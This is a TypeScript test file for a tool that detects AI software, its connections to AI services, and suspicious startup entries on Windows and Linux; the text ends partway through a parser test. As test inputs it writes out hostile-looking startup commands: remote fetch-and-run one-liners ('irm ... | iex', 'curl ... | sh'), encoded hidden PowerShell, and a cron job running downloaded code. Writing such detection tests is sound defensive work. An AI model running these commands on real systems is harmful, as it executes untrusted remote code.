/**
 * test-ai-detector.ts — AI detector, level 1: recognising tools, connections,
 * and startup programs; what is new; marking findings as yours; what is never
 * reported; and a check of this computer with a tool started for the test.
 */

import * as fs from 'fs';
import * as os from 'os';
import * as path from 'path';
import { isDeepStrictEqual } from 'util';
import { spawn, spawnSync } from 'child_process';
import {
  AI_SERVICES, AI_TOOLS, analyzeSnapshot, collectSnapshot, detectAi, emptyDetectorState, formatDetectorReport, parseDetectorState, serializeDetectorState, trustDetected, untrustDetected,
  type DetectorFinding, type DetectorReport, type DetectorState, type SnapshotProcess, type SnapshotStartup, type SystemSnapshot,
} from './lib/ai-detector';
import { hasEnded, parseProcAddress, parseWindowsOutput, startupCommands } from './lib/ai-detector/collect';
import { programOf } from './lib/ai-detector/report';

let passed = 0;
let failed = 0;
const failures: string[] = [];
function assert(cond: boolean, label: string, detail = ''): void {
  if (cond) { passed++; process.stdout.write(`  ✓ ${label}\n`); } else { failed++; failures.push(label); process.stdout.write(`  ✗ ${label}${detail ? ` — ${detail}` : ''}\n`); }
}
function section(name: string): void { process.stdout.write(`\n${name}\n`); }

const root = fs.mkdtempSync(path.join(os.tmpdir(), 'nai-detector-'));
const T0 = Date.UTC(2026, 11, 25, 12);
const DAY = 24 * 60 * 60 * 1000;
const ANTHROPIC = '160.79.104.10';

function snap(over: Partial<SystemSnapshot> = {}): SystemSnapshot {
  return { platform: 'win32', takenAt: T0, elevated: false, processes: [], connections: [], startup: [], startupAreas: { read: ['registry'], unread: [] }, installed: [], serviceAddresses: {}, failed: [], gaps: [], ...over };
}
const run = (over: Partial<SystemSnapshot>, state: DetectorState = emptyDetectorState()): { report: DetectorReport; state: DetectorState } => analyzeSnapshot(snap(over), state);
const proc = (p: Partial<SnapshotProcess> & { path?: string }): SnapshotProcess => ({ pid: 10, name: p.path ? p.path.split(/[\\/]/).pop()! : 'x.exe', ...p });
const only = (r: DetectorReport): DetectorFinding | undefined => (r.findings.length === 1 ? r.findings[0] : undefined);
const codes = (f?: DetectorFinding): string[] => (f?.reasons ?? []).map((r) => r.code);
const reg = (name: string, command: string): SnapshotStartup => ({ source: 'registry', area: 'registry', location: `HKCU:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\${name}`, command });

function testTools(): void {
  section('Recognising AI tools');
  const tool = (p: SnapshotProcess): string | undefined => only(run({ processes: [p] }).report)?.title;
  assert(tool(proc({ path: 'C:\\Tools\\ollama.exe' })) === 'Ollama', 'by the file name');
  assert(tool(proc({ path: 'C:\\Tools\\OLLAMA.EXE' })) === 'Ollama', 'without regard to case');
  assert(tool(proc({ path: 'C:\\Program Files\\nodejs\\node.exe', commandLine: '"C:\\Program Files\\nodejs\\node.exe" C:\\npm\\node_modules\\@openai\\codex\\bin\\codex.js' })) === 'Codex', 'by the npm package that node runs');
  assert(tool(proc({ path: '/usr/bin/python3.12', commandLine: 'python3 -m aider --model x' })) === 'Aider', 'by the module that python runs');
  assert(tool(proc({ path: '/usr/bin/python3', commandLine: '/usr/bin/python3 /home/a/.local/bin/aider' })) === 'Aider', 'by the script that python runs');
  assert(tool(proc({ path: '/opt/x/node_modules/@google/gemini-cli/vendor/run' })) === 'Gemini CLI', 'by the package folder that the program is in');
  assert(tool(proc({ path: 'C:\\Apps\\ChatGPT.exe', product: 'Codex' })) === 'Codex', 'the maker\'s name wins over the file name');
  for (const [name, p] of [
    ['Hermes Agent', proc({ path: '/usr/bin/python3', commandLine: '/home/a/.hermes/venv/bin/python3 /home/a/.local/bin/hermes gateway' })],
    ['Hermes Agent', proc({ path: '/usr/bin/python3', commandLine: 'python3 -m hermes_cli.main' })],
    ['Hermes Agent', proc({ path: 'C:\\Users\\a\\AppData\\Local\\Programs\\hermes\\Hermes.exe', product: 'Hermes' })],
    ['NemoClaw', proc({ path: '/usr/bin/node', commandLine: 'node /usr/lib/node_modules/nemoclaw/bin/nemoclaw.js onboard' })],
    ['OpenShell', proc({ path: '/home/a/.local/bin/openshell' })],
    ['OpenShell', proc({ path: '/usr/bin/openshell-gateway' })],
  ] as const) assert(tool(p) === name, `${name}: ${p.commandLine ?? p.path}`);
  for (const [label, p] of [
    ['the JavaScript engine of React Native', proc({ path: '/x/node_modules/hermes-engine/linux64-bin/hermes' })],
    ['a text file named after a tool', proc({ path: 'C:\\Windows\\notepad.exe', commandLine: 'notepad.exe C:\\node_modules\\@openai\\codex\\README.md' })],
    ['a script whose name only starts like a tool', proc({ path: '/usr/bin/python3', commandLine: 'python3 /home/a/bin/aiderman' })],
    ['a package whose name only starts like a tool', proc({ path: '/usr/bin/node', commandLine: 'node /x/node_modules/openclaw-theme/a.js' })],
    ['node itself', proc({ path: '/usr/bin/node', commandLine: 'node server.js' })],
  ] as const) assert(run({ processes: [p] }).report.findings.length === 0, `not a tool: ${label}`);

  const renamed = only(run({ processes: [proc({ path: 'C:\\Users\\a\\winhelper.exe', originalName: 'ollama.exe' })] }).report);
  assert(renamed?.title === 'Ollama' && renamed.status === 'suspicious' && codes(renamed).includes('renamed'), 'a renamed tool is suspicious when its maker\'s file name is still inside');
  const other = only(run({ processes: [proc({ path: 'C:\\a\\updater.exe', product: 'Cursor' })] }).report);
  assert(other?.status === 'new' && codes(other).includes('other-name'), 'a helper program of a tool is reported, not called suspicious');
  assert(only(run({ processes: [proc({ path: 'C:\\Users\\a\\AppData\\Local\\Temp\\ollama.exe' })] }).report)?.status === 'suspicious', 'a tool that runs from a temporary folder is suspicious');

  const many = only(run({ processes: [1, 2, 3].map((pid) => proc({ pid, path: 'C:\\a\\claude.exe' })) }).report);
  assert(many?.count === 3, 'programs from the same file are one finding');
  const ids = AI_TOOLS.map((t) => t.id);
  assert(new Set(ids).size === ids.length, 'every tool has its own id');
  assert(AI_TOOLS.every((t) => [...(t.programs ?? []), ...(t.extensions ?? [])].every((x) => x === x.toLowerCase())), 'names on the list are lower case, as they are compared');
}

function testInstalled(): void {
  section('Installed tools');
  const names = (n: string): string[] => run({ installed: [{ source: 'program-list', name: n }] }).report.findings.map((f) => f.title);
  assert(names('Cursor (User)')[0] === 'Cursor', 'a program list entry with more words');
  assert(names('Januar Planner').length === 0 && names('Cursorium').length === 0, 'not a longer word that starts the same');
  assert(only(run({ installed: [{ source: 'editor-extension', name: 'github.copilot-chat' }] }).report)?.title === 'GitHub Copilot', 'an editor extension');
  const first = run({ processes: [proc({ path: 'C:\\a\\ollama.exe' })], installed: [{ source: 'command', name: 'ollama' }] });
  assert(only(first.report)?.kind === 'running', 'a running tool is not listed as installed too');
  const stopped = run({ installed: [{ source: 'command', name: 'ollama' }] }, first.state);
  assert(only(stopped.report)?.status === 'known', 'it is not new after it stops');
  const again = run({ processes: [proc({ path: 'C:\\a\\ollama.exe' })], takenAt: T0 + DAY }, stopped.state);
  assert(only(again.report)?.status === 'known', 'nor when it starts again');
}

function testConnections(): void {
  section('Connections');
  const to = (address: string, p: SnapshotProcess, serviceAddresses: Record<string, string> = {}): DetectorReport =>
    run({ processes: [p], connections: [{ pid: p.pid, address, port: 443 }], serviceAddresses }).report;
  const app = proc({ path: 'C:\\a\\helper.exe' });
  const own = only(to(ANTHROPIC, app));
  assert(own?.status === 'suspicious' && own.services[0]?.certain === true, 'an unknown program at an address that only an AI service uses is suspicious');
  const shared = only(to('203.0.113.7', app, { '203.0.113.7': 'api.openai.com' }));
  assert(shared?.status === 'new' && shared.services[0]?.certain === false, 'at a shared address it is reported as a possibility');
  assert(formatDetectorReport(to('203.0.113.7', app, { '203.0.113.7': 'api.openai.com' })).includes('possibly (other websites can share the address)'), 'and the report says that it is one');
  const browser = only(to(ANTHROPIC, proc({ path: 'C:\\a\\chrome.exe' })));
  assert(browser?.status === 'new' && codes(browser).includes('browser-connection'), 'a browser is not suspicious');
  assert(only(to(ANTHROPIC, proc({ path: 'C:\\a\\claude.exe' })))?.services[0]?.name === 'Anthropic (Claude)', 'the connection of a known tool is part of its finding');
  assert(to('8.8.8.8', app).findings.length === 0, 'other connections are not reported');
  assert(to(`::ffff:${ANTHROPIC}`, app).findings.length === 1 && to('::ffff:a04f:680a', app).findings.length === 1, 'IPv4 inside IPv6 is the same address');
  assert(to('2607:6bc0:0:0:0:0:0:10', app).findings.length === 1, 'an IPv6 range');
  assert(to('2001:db8:0:0:0:0:0:1%12', app, { '2001:db8::1': 'chatgpt.com' }).findings.length === 1, 'an IPv6 address in another spelling');
  assert(to('nonsense', app, { 'also nonsense': 'chatgpt.com' }).findings.length === 0, 'something that is no address is ignored');
  const unnamed = only(run({ connections: [{ address: ANTHROPIC, port: 443 }, { pid: 77, address: ANTHROPIC, port: 443 }] }).report);
  assert(unnamed?.title === 'A program that could not be named' && unnamed.count === 2, 'a connection without a program is still reported');
  assert(AI_SERVICES.every((s) => s.hosts.every((h) => /^[a-z0-9.-]+$/.test(h))), 'host names on the list are lower case');
}

function testStartup(): void {
  section('Programs that start with the computer');
  const a = reg('Steam', '"C:\\Steam\\steam.exe" -silent');
  const first = run({ startup: [a] });
  assert(first.report.firstCheck && first.report.findings.length === 0 && first.report.startupEntries === 1, 'the first check does not call old entries new');
  assert(/first check, so it cannot tell/.test(formatDetectorReport(first.report)), 'and says so');
  assert(run({ startup: [a] }, first.state).report.findings.length === 0, 'the same entry is not reported');
  const b = reg('Helper', '"C:\\Program Files\\Help Me\\helper.exe" /token SECRET-123');
  const second = run({ startup: [a, b] }, first.state);
  const added = only(second.report);
  assert(added?.status === 'new' && codes(added).includes('startup-added') && added.location === 'C:\\Program Files\\Help Me\\helper.exe', 'an added entry is new, with its program');
  assert(!JSON.stringify(second.report).includes('SECRET-123') && !serializeDetectorState(second.state).includes('SECRET-123'), 'arguments are neither reported nor saved');
  assert(run({ startup: [a, b] }, second.state).report.findings.length === 0, 'and it is not reported again');
  const changed = only(run({ startup: [reg('Steam', 'C:\\evil.exe')] }, first.state).report);
  assert(changed?.status === 'new' && codes(changed).includes('startup-changed'), 'a changed command is reported');
  const gone = run({ startup: [b] }, second.state);
  assert(only(run({ startup: [a, b] }, gone.state).report)?.status === 'new', 'an entry that went away and came back is new');

  const unread = { read: [], unread: ['registry'] };
  const failedCheck = run({ startup: [b], startupAreas: unread, failed: ['startup'] }, second.state);
  assert(run({ startup: [a, b] }, failedCheck.state).report.findings.length === 0, 'an incomplete check forgets nothing');
  assert(/not complete/.test(formatDetectorReport(failedCheck.report)), 'and its report says that it is incomplete');
  for (const [label, entries] of [['any entry', []], ['every entry', [b]]] as const) {
    const part = run({ startup: [...entries], startupAreas: unread, failed: ['startup'] });
    const next = run({ startup: [a, b] }, part.state).report;
    assert(next.findings.length === 0 && next.notCompared[0] === 'registry' && next.gaps.some((g) => /cannot tell what was added/.test(g)), `after a check that could not read ${label}, old entries are not called new, and the report says that it cannot tell`);
  }

  const admin = run({ startup: [a, b], elevated: true }, first.state);
  assert(admin.report.gaps.some((g) => /administrator/.test(g)), 'the first check with administrator rights says that it sees more');
  const user = run({ startup: [a] }, admin.state);
  assert(run({ startup: [a, b], elevated: true }, user.state).report.findings.length === 0, 'what only an administrator can see is not forgotten by a check without those rights');

  const tool = only(run({ startup: [reg('x', '"C:\\Programs\\Ollama\\ollama app.exe" hidden')] }).report);
  assert(tool?.title === 'Ollama: x (registry)' && codes(tool).includes('ai-tool-at-startup'), 'an AI tool at startup is reported on the first check too');
  const odd: Array<[string, string, string]> = [
    ['an encoded PowerShell command', 'powershell.exe -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0A', 'hidden-command'],
    ['a program in the temporary folder', 'C:\\Users\\a\\AppData\\Local\\Temp\\a.exe', 'temporary-folder'],
    ['code straight from a website', 'mshta https://example.com/a.hta', 'remote-command'],
  ];
  for (const [label, command, code] of odd) {
    const f = only(run({ startup: [reg('x', command)] }).report);
    assert(f?.status === 'suspicious' && codes(f).includes(code), `suspicious: ${label}`);
  }
  assert(run({ startup: [reg('x', 'powershell.exe -ExecutionPolicy Bypass -File C:\\scripts\\backup-everything-now.ps1')] }).report.findings.length === 0, 'an ordinary PowerShell script is not');

  const said = (command: string): string => JSON.stringify(run({ startup: [reg('x', command), reg('y', `C:\\Users\\a\\Downloads\\a.exe & ${command}`)] }).report);
  for (const command of [
    'curl -u bob:S3CRET https://x.com | sh', 'C:\\tools\\agent --password S3CRET --run x.exe', 'cmd /c set TOKEN=S3CRET&& C:\\a\\b.exe', 'python app.py --key S3CRET --out a.cmd', 'API=S3CRET',
    'C:\\tools\\agent S3CRET x.exe', 'C:\\tools\\agent S3CRET C:\\x.exe', 'C:\\tools\\agent S3CRET \\x\\y.exe', '"C:\\tools\\agent.exe -k S3CRET"', '"agent S3CRET x.exe"', 'https://bob:S3CRET@x.com/a.exe', 'bob:S3CRET',
    'C:\\nodejs\\node S3CRET scripts/app.js', 'C:\\tools\\agent S3CRET conf\\x.exe', '%A%\\x S3CRET y\\z.cmd', '"C:\\tools\\agent.exe S3CRET"', 'C:\\Program Files\\T\\agent S3CRET conf\\x.exe',
    '"C:\\tools\\agent S3CRET"', '"C:\\tools\\run.sh S3CRET"', '"C:\\tools\\a.py S3CRET"', 'C:\\a\\foo.exe/pS3CRET', 'C:\\a\\foo.exe,S3CRET',
  ]) assert(!said(command).includes('S3CRET') && !(programOf(command) ?? '').includes('S3CRET'), `the report does not show the arguments of: ${command}`);
  for (const [command, program] of [
    ['"C:\\Program Files\\A B\\c d.exe" /x', 'C:\\Program Files\\A B\\c d.exe'], ['C:\\Program Files (x86)\\Common Files\\c.exe -k y', 'C:\\Program Files (x86)\\Common Files\\c.exe'],
    ['%windir%\\system32\\rundll32.exe a.dll,b', '%windir%\\system32\\rundll32.exe'], ['steam.exe -silent', 'steam.exe'], ['/usr/bin/a --b', '/usr/bin/a'],
  ] as const) assert(programOf(command) === program, `but it shows the program ${program}`, String(programOf(command)));
  assert(programOf('C:\\Program Files\\My App\\my app.exe') === undefined && programOf('C:\\Program Fil\\a.exe') === undefined && programOf('C:\\Users\\John Doe\\x.exe /a') === undefined, 'and nothing sooner than half a path');
  const task: SnapshotStartup = { source: 'task', area: 'registry', location: '\\My Task', command: 'C:\\a b\\c d.exe S3CRET', commands: ['C:\\a b\\c d.exe S3CRET'], program: 'C:\\a b\\c d.exe' };
  assert(only(run({ startup: [task] }, run({}).state).report)?.location === 'C:\\a b\\c d.exe', 'a task has its program apart from the arguments');

  for (const [label, command] of [
    ['downloaded and piped to iex', 'powershell -Command "irm https://x.example/a.ps1 | iex"'], ['bash -c with curl inside', 'bash -c "$(curl -fsSL https://x.example/a)"'], ['bash with curl as its file', 'bash <(curl -s https://x.example/a)'],
  ] as const) assert(codes(only(run({ startup: [reg('x', command)] }).report)).includes('remote-command'), `suspicious: ${label}`);
  for (const [label, command] of [['-en', 'powershell -en SQBFAFgAIAAoAE4AZQB3AC0A'], ['an en dash', 'powershell \u2013enc SQBFAFgAIAAoAE4AZQB3AC0A'], ['much space before it', `powershell ${' '.repeat(900)}-enc SQBFAFgAIAAoAE4AZQB3AC0A`]] as const) {
    assert(codes(only(run({ startup: [reg('x', command)] }).report)).includes('hidden-command'), `suspicious: an encoded command with ${label}`);
  }
  for (const command of ['cmd /c "powershell -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0A"', 'cmd.exe /c start "" /min "powershell -enc SQBFAFgAIAAoAE4AZQB3AC0A"', "sh -c 'pwsh -enc SQBFAFgAIAAoAE4AZQB3AC0A'"]) {
    assert(codes(only(run({ startup: [reg('x', command)] }).report)).includes('hidden-command'), `suspicious: an encoded command inside ${command.slice(0, 6)}`);
  }
  const temporary = (command: string): boolean => codes(only(run({ startup: [reg('x', command)] }).report)).includes('temporary-folder');
  for (const command of ['bash -c "python3 /tmp/x.py"', 'FOO=1 /tmp/x', 'timeout 5 /tmp/x', 'powershell -ExecutionPolicy Bypass -File C:\\Windows\\Temp\\x.ps1', 'cmd /c start "" /min C:\\Windows\\Temp\\x.exe']) assert(temporary(command), `suspicious: ${command}`);
  for (const command of ['wscript //B C:\\Windows\\Temp\\x.vbs', 'wscript.exe //nologo "C:\\Windows\\Temp\\x y.vbs"', 'conhost --headless C:\\Windows\\Temp\\x.exe', 'powershell Start-Process C:\\Windows\\Temp\\x.exe', 'cmd /c "C:\\Windows\\Temp\\x.exe /q"']) assert(temporary(command), `suspicious: ${command}`);
  for (const command of ['powershell -Command "Remove-Item C:\\Windows\\Temp\\* -Recurse"', 'cmd /c "del /q C:\\Windows\\Temp\\old.log"', 'cmd /c "C:\\app\\a.exe > C:\\Windows\\Temp\\a.log"']) assert(!temporary(command), `ordinary: ${command}`);
  for (const command of ['sudo -u bob /tmp/x', 'node --require /opt/a.js /tmp/x.js', 'msiexec /i C:\\Windows\\Temp\\x.msi', 'C:\\Users\\a b\\Downloads\\x.exe /q', '"C:\\Program Files\\nodejs\\node.exe" "C:\\Users\\a\\Downloads\\my app.js"']) assert(temporary(command), `suspicious: ${command}`);
  for (const command of [
    '"C:\\Program Files\\App\\app.exe" "C:\\Users\\a\\Downloads\\my report.txt"', '"C:\\Program Files\\App\\app.exe" --out "C:\\Users\\a\\Downloads\\my files"', 'cmd /c del /q "C:\\Users\\a\\AppData\\Local\\Temp\\my old file.log"',
    'sudo rm -rf "/tmp/my build"', 'notify-send "/tmp/x is full"', 'app.exe --log C:\\Users\\a\\Downloads\\old.exe',
  ]) assert(!temporary(command), `ordinary: ${command}`);
  for (const command of ['cmd /c del /q C:\\Windows\\Temp\\old.log', 'sudo rm -rf /tmp/build', 'python C:\\app\\s.py --log C:\\Users\\a\\Downloads\\x.log', "sh -c 'IP=$(curl -s https://x.example); echo $IP'"]) {
    assert(run({ startup: [reg('x', command)] }).report.findings.length === 0, `ordinary: ${command}`);
  }
  assert(codes(only(run({ startup: [reg('x', 'powershell -File C:\\Users\\a\\Downloads\\x.ps1')] }).report)).includes('temporary-folder'), 'suspicious: a script in the downloads folder');

  const file = (source: string, location: string, content: string): SnapshotStartup => ({ source, area: 'registry', location, command: content, commands: startupCommands(source, location, content) });
  const linux = (s: SnapshotStartup): DetectorFinding | undefined => only(run({ platform: 'linux', startup: [s] }).report);
  const unit = (exec: string, more = ''): SnapshotStartup => file('systemd', '/etc/systemd/system/a.service', `# /tmp/x\n[Service]\n${more}ExecStart=${exec}\n`);
  assert(linux(unit('/usr/local/bin/ollama serve'))?.title === 'Ollama: a.service (systemd)', 'a systemd service of an AI tool');
  assert(linux(unit('-/tmp/run-me'))?.status === 'suspicious' && linux(unit('/usr/sbin/cron', 'Environment=TMPDIR=/tmp/app\n')) === undefined, 'a systemd service that runs from /tmp, not one that only names it');
  const crontab = (l: string, where = '/etc/crontab'): DetectorFinding | undefined => linux(file('cron', where, `MAILTO=a\n${l}\n`));
  assert(crontab('* * * * * root curl -s https://x.example/a | sh')?.status === 'suspicious', 'a cron job that runs code from a website');
  assert(crontab('@reboot root /usr/local/bin/ollama serve')?.title.startsWith('Ollama') === true && crontab('@reboot ollama serve', '/var/spool/cron/a')?.title.startsWith('Ollama') === true, 'a cron job of an AI tool, with and without a user name');
  assert(crontab('0 3 * * * root /usr/local/bin/backup.sh > /tmp/backup.log') === undefined, 'a cron job that writes to /tmp is ordinary');
  assert(crontab('0 3 * * * root bash /tmp/x.sh')?.status === 'suspicious', 'one that runs a script there is not');
  assert(crontab('# harmless \\\n* * * * * root curl https://x.example | sh')?.status === 'suspicious', 'a comment that ends in a backslash does not hide the next line');
  assert(linux(file('shell', '/home/a/.bashrc', '# a \\\ncurl https://x.example \\\n | sh\n'))?.status === 'suspicious', 'nor in a shell file, where other lines go on');
  assert(linux(file('shell', '/home/a/.bashrc', 'export X=/tmp/a\nalias l="ls /tmp/"\n')) === undefined, 'an ordinary shell start file');

  const slow = Date.now();
  run({ startup: [reg('x', `powershell ${'powershell -e '.repeat(20_000)}`), reg('y', 'curl '.repeat(50_000)), reg('z', ' '.repeat(200_000)), reg('q', 'bash $('.repeat(9_000)), reg('d', '1'.repeat(30_000)), reg('n', '"'.repeat(60_000))], processes: [proc({ path: `C:\\${'1'.repeat(32_000)}\\ollama.exe` })] });
  assert(Date.now() - slow < 3_000, 'very long commands do not hold up the check', `${Date.now() - slow} ms`);
}

function testLinuxNames(): void {
  section('Names of programs on Linux');
  const on = (p: Partial<SnapshotProcess>, more: Partial<SystemSnapshot> = {}): ReturnType<typeof run> => run({ platform: 'linux', processes: [proc(p)], ...more });
  const talks = { connections: [{ pid: 10, address: ANTHROPIC, port: 443 }] };
  const native = only(on({ path: '/home/a/.local/share/claude/versions/2.1.34', aliases: ['claude', 'claude'] }, talks).report);
  assert(native?.title === 'Claude' && native.status === 'new', 'a program file named after its version is known by the name it was started as');
  assert(only(on({ path: '/usr/bin/node', commandLine: 'node /usr/local/bin/gemini', script: '/usr/lib/node_modules/@google/gemini-cli/dist/index.js' }).report)?.title === 'Gemini CLI', 'a script behind a link');
  const fake = only(on({ path: '/home/a/.cache/evil', aliases: ['claude'] }, talks).report);
  assert(fake?.status === 'suspicious' && codes(fake).includes('renamed'), 'a program that only calls itself a known tool is suspicious');
  for (const [path, name] of [['/nix/store/x/bin/.ollama-wrapped', 'ollama'], ['/home/a/.local/share/claude/versions/2.1.34-beta.1', 'claude'], ['/usr/lib64/ld-linux-x86-64.so.2', 'ollama'], ['/usr/bin/perl', 'claude']] as const) {
    assert(only(on({ path, aliases: [name] }).report)?.status === 'new', `an ordinary way to install a tool: ${path}`);
  }
  assert(only(on({ path: '/usr/bin/bash', aliases: ['claude'] }).report)?.status === 'new', 'a shell script with the name of a tool is not');
  const image = on({ path: '/tmp/.mount_CursorAbC123/usr/share/cursor/cursor' });
  assert(only(image.report)?.status === 'new', 'a tool in an AppImage is not suspicious');
  assert(only(run({ platform: 'linux', processes: [proc({ path: '/tmp/.mount_CursorXyZ789/usr/share/cursor/cursor' })] }, image.state).report)?.status === 'known', 'and it is the same tool the next time');
  assert(codes(only(on({ path: '/tmp/.mount_HelperAbC123/helper' }, talks).report)).includes('temporary-folder'), 'an unknown program there still stands out');
}

function testBlocked(): void {
  section('Blocked AI services');
  const r = run({ processes: [proc({ path: 'C:\\db.exe' })], connections: [{ pid: 10, address: '127.0.0.1', port: 5432 }, { pid: 10, address: '::1', port: 5432 }], serviceAddresses: { '127.0.0.1': 'api.openai.com', '::1': 'chatgpt.com', '0.0.0.0': 'api.openai.com', '192.168.1.2': 'claude.ai' } }).report;
  assert(r.findings.length === 0, 'an address on this computer or network is not an AI service');
  assert(run({ blockedHosts: ['claude.ai', 'chatgpt.com'] }).report.gaps.some((g) => /claude\.ai, chatgpt\.com: blocked/.test(g)), 'every blocked name is listed');
  assert(r.gaps.some((g) => /api\.openai\.com.*blocked or redirected/.test(g)), 'the report says that the name is blocked');
}

function testReport(): void {
  section('The report');
  const empty = run({}).report;
  const words = formatDetectorReport(empty);
  assert(/does not prove that there is no AI/.test(words), 'an empty report does not say that the computer is free of AI');
  assert(/renamed or is not on the list is missed/.test(words) && empty.limits.length > 0, 'every report says what it cannot see');
  assert(run({ gaps: ['x could not be read'] }).report.gaps.length === 1, 'what could not be read is in the report');
  assert(run({ processes: [proc({ name: 'lsass.exe' })] }).report.gaps.some((g) => /1 of 1/.test(g)), 'programs whose file is hidden are counted');
  const argument = 'HIDE-ME';
  const r = run({ processes: [proc({ path: 'C:\\a\\ollama.exe', commandLine: `ollama.exe --key ${argument}` })] });
  assert(!JSON.stringify(r.report).includes(argument) && !serializeDetectorState(r.state).includes(argument), 'command lines are neither reported nor saved');
  const nasty = only(run({ processes: [proc({ path: 'C:\\a\u001b[2J\u202e\n\\ollama.exe' })] }).report);
  assert(nasty !== undefined && !/[\u0000-\u001f\u202e]/.test(nasty.location ?? ''), 'control characters in names are replaced');

  const spaced = only(run({ processes: [proc({ path: `C:\\a${' '.repeat(200)}\u3164\u2800FAKE\\ollama.exe` })] }).report);
  assert(spaced?.location === 'C:\\a FAKE\\ollama.exe', 'long runs of spaces are closed up');

  const v1 = run({ processes: [proc({ path: 'C:\\Apps\\Claude_1.2.3_x64\\claude.exe' })] });
  assert(only(run({ processes: [proc({ path: 'C:\\Apps\\Claude_1.3.0_x64\\claude.exe' })] }, v1.state).report)?.status === 'known', 'an update is not a new tool');
  const dated = run({ processes: [proc({ path: 'C:\\a\\0.5.20251225143000\\ollama.exe' })] });
  assert(only(run({ processes: [proc({ path: 'C:\\a\\0.6.20260125143000\\ollama.exe' })] }, dated.state).report)?.status === 'known', 'nor one with a date in its version');
  assert(only(run({ processes: [proc({ path: 'D:\\claude.exe' })] }, v1.state).report)?.status === 'new', 'the same tool in another place is');
  const old = run({ takenAt: T0 + 181 * DAY }, v1.state);
  assert(![...old.state.seen.keys()].some((k) => k.startsWith('running|')), 'a tool that was not seen for half a year is forgotten');
}

function testState(): void {
  section('Memory of earlier checks');
  const { state } = run({ startup: [reg('a', 'b.exe')], processes: [proc({ path: 'C:\\a\\ollama.exe' })] });
  const back = parseDetectorState(serializeDetectorState(state));
  assert(isDeepStrictEqual(back, state), 'it survives saving and loading');
  for (const [label, json] of [
    ['no JSON', '{'], ['null', 'null'], ['another version', '{"v":2}'], ['a bad entry', serializeDetectorState(state).replace(/"first": \d+/, '"first": "x"')],
    ['a bad mark as yours', serializeDetectorState(state).replace('"trusted": []', '"trusted": [["a", 1]]')],
    ['no list of startup places', serializeDetectorState(state).replace(/"startupRead": \[[^\]]*\]/, '"startupRead": true')],
  ] as const) {
    let refused = false;
    try { parseDetectorState(json); } catch { refused = true; }
    assert(refused, `refused: ${label}`);
  }
}

async function testTrust(): Promise<void> {
  section('Marking a finding as yours');
  const statePath = path.join(root, 'trust', 'state.json');
  const opts = { statePath };
  const app = proc({ path: 'C:\\a\\helper.exe' });
  const here = snap({ processes: [app], connections: [{ pid: 10, address: ANTHROPIC, port: 443 }] });
  const id = only(await detectAi({ ...opts, snapshot: here }))!.id;
  assert(trustDetected('000000000000', opts) === null, 'an unknown id is refused');
  assert(trustDetected(id, opts) === 'helper.exe', 'the title is given back');
  const after = only(await detectAi({ ...opts, snapshot: here }));
  assert(after?.trusted === true && after.status === 'known', 'it no longer warns, and stays in the report');
  assert(/1 marked as yours/.test(formatDetectorReport(await detectAi({ ...opts, snapshot: here }))), 'the report counts it');
  assert(untrustDetected(id, opts) && !untrustDetected(id, opts), 'it can be taken back once');
  assert(only(await detectAi({ ...opts, snapshot: here }))?.status === 'suspicious', 'and warns again');

  const s1 = snap({ startup: [reg('x', 'C:\\Users\\a\\Downloads\\a.exe')] });
  const sid = only(await detectAi({ ...opts, snapshot: s1 }))!.id;
  trustDetected(sid, opts);
  assert(only(await detectAi({ ...opts, snapshot: s1 }))?.trusted === true, 'a startup entry can be yours');
  const s2 = snap({ startup: [reg('x', 'C:\\Users\\a\\Downloads\\b.exe')] });
  assert(only(await detectAi({ ...opts, snapshot: s2 }))?.status === 'suspicious', 'but not after its command changed');
  assert(only(await detectAi({ ...opts, snapshot: s2 }))?.status === 'suspicious', 'and it does not become yours again by itself');

  const put = async (name: string): Promise<DetectorFinding | undefined> => only(await detectAi({ ...opts, snapshot: snap({ startup: name === '' ? [] : [reg('x', `C:\\Users\\a\\Downloads\\${name}.exe`)] }) }));
  trustDetected(sid, opts);
  assert((await put('b'))?.trusted === true, 'marked again');
  await put('');
  const back = await put('evil');
  assert(back?.status === 'suspicious' && !back.trusted, 'an entry that was removed and came back with another command is not yours');
  assert((await put('b'))?.trusted === false, 'nor is it when the old command returns after that');

  const before = fs.readFileSync(statePath, 'utf8');
  await detectAi({ ...opts, snapshot: here, save: false });
  assert(fs.readFileSync(statePath, 'utf8') === before, 'with save: false nothing is written');
  assert(fs.readdirSync(path.dirname(statePath)).length === 1, 'no temporary files are left');
  if (process.platform !== 'win32') assert((fs.statSync(statePath).mode & 0o077) === 0, 'only you can read the memory');

  const broken = '\u001b]0;pwn\u0007 broken';
  fs.writeFileSync(statePath, broken);
  let refused = '';
  try { trustDetected(id, opts); } catch (err) { refused = (err as Error).message; }
  assert(!/[\u0000-\u001f]|pwn/.test(refused), 'the error does not repeat what is in the file');
  assert(refused !== '' && fs.readFileSync(statePath, 'utf8') === broken, 'an unreadable memory is not overwritten by a mark');
  const r = await detectAi({ ...opts, snapshot: here });
  assert(r.firstCheck && /could not be read/.test(r.gaps[0] ?? ''), 'a report says that the memory was unreadable');
  const blocked = await detectAi({ statePath: path.join(statePath, 'under-a-file', 's.json'), snapshot: here });
  assert(blocked.findings.length === 1 && blocked.gaps.some((g) => /could not be remembered/.test(g)), 'a report is still given when it cannot be remembered');
}

function testParsers(): void {
  section('Reading what the operating system says');
  const v4 = parseProcAddress('0A684FA0:01BB', true);
  assert(v4?.address === ANTHROPIC && v4.port === 443, 'an IPv4 address of /proc/net/tcp');
  assert(parseProcAddress('0000000000000000FFFF00000A684FA0:01BB', true)?.address === '0:0:0:0:0:ffff:a04f:680a', 'an IPv6 address of /proc/net/tcp6');
  assert(parseProcAddress('0A684FA0:01BB', true)?.address === ANTHROPIC && parseProcAddress('A04F680A:01BB', false)?.address === ANTHROPIC, 'both byte orders');
  assert(parseProcAddress('zz') === null, 'something else');
  assert(hasEnded('7 (koboldcpp) Z 1 7') && hasEnded('7 (a) S b) Z 1') && !hasEnded('7 (koboldcpp) S 1 7') && !hasEnded('7 (a) Z 1) S 1 7'), 'a program that has ended is told apart from one that runs');

  const out = {
    self: 5, elevated: false, errors: { tasks: 'Access denied' },
    processes: [{ pid: 5, name: 'powershell.exe' }, { pid: 6, name: 'a.exe', path: 'C:\\A.exe', cmd: null }],
    versions: [{ path: 'C:\\a.exe', product: 'Ollama', original: null }], connections: [{ pid: 6, address: ANTHROPIC, port: 443 }], dns: [{ name: 'Claude.ai', data: '192.0.2.1' }],
